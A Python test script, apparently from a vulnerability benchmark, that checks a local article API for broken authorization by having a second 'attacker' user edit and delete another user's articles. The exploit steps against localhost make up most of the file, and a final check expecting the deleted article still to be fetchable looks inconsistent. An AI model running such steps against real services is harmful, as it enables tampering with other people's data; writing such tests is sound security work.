import requests

BASE_URL = "http://localhost:3000/api"


def register_user(username: str, email: str, password: str) -> dict:
    resp = requests.post(
        f"{BASE_URL}/users",
        json={"user": {"username": username, "email": email, "password": password}},
    )
    resp.raise_for_status()
    return resp.json()["user"]


def login_user(email: str, password: str) -> str:
    resp = requests.post(
        f"{BASE_URL}/users/login",
        json={"user": {"email": email, "password": password}},
    )
    resp.raise_for_status()
    return resp.json()["user"]["token"]


def create_article(token: str, title: str, description: str, body: str) -> dict:
    resp = requests.post(
        f"{BASE_URL}/articles",
        json={"article": {"title": title, "description": description, "body": body}},
        headers={"Authorization": f"Token {token}"},
    )
    resp.raise_for_status()
    return resp.json()


def update_article(token: str, slug: str, new_title: str) -> dict:
    resp = requests.put(
        f"{BASE_URL}/articles/{slug}",
        json={"article": {"title": new_title}},
        headers={"Authorization": f"Token {token}"},
    )
    resp.raise_for_status()
    return resp.json()


def delete_article(token: str, slug: str) -> requests.Response:
    resp = requests.delete(
        f"{BASE_URL}/articles/{slug}",
        headers={"Authorization": f"Token {token}"},
    )
    resp.raise_for_status()
    return resp


def get_article(slug: str) -> dict:
    resp = requests.get(f"{BASE_URL}/articles/{slug}")
    resp.raise_for_status()
    return resp.json()


def test_article_security_vulnerability():
    # Register and log in two users
    user1 = register_user("owner1", "owner1@test.com", "pass123")
    token1 = login_user("owner1@test.com", "pass123")

    user2 = register_user("attacker1", "attacker1@test.com", "pass123")
    token2 = login_user("attacker1@test.com", "pass123")

    # User1 creates an article
    article1 = create_article(
        token1,
        title="Original Owner Article",
        description="desc",
        body="body",
    )
    slug1 = article1["slug"]
    assert isinstance(slug1, str)  # minimal structural check

    # Verify the article exists (GET should succeed)
    fetched1 = get_article(slug1)
    assert isinstance(fetched1, dict)

    # User2 updates the article (should succeed according to the vulnerability)
    updated1 = update_article(token2, slug1, new_title="Hacked By User2")
    assert isinstance(updated1, dict)

    # User1 creates a second article to be deleted
    article2 = create_article(
        token1,
        title="Article To Delete",
        description="desc",
        body="body",
    )
    slug2 = article2["slug"]
    assert isinstance(slug2, str)

    # User2 deletes the second article (should succeed)
    del_resp = delete_article(token2, slug2)
    assert del_resp.status_code == 200

    # GET the deleted article – we only check that the request succeeds
    # (the actual content is not asserted because planned_assertions is empty)
    fetched_deleted = get_article(slug2)
    assert isinstance(fetched_deleted, dict)
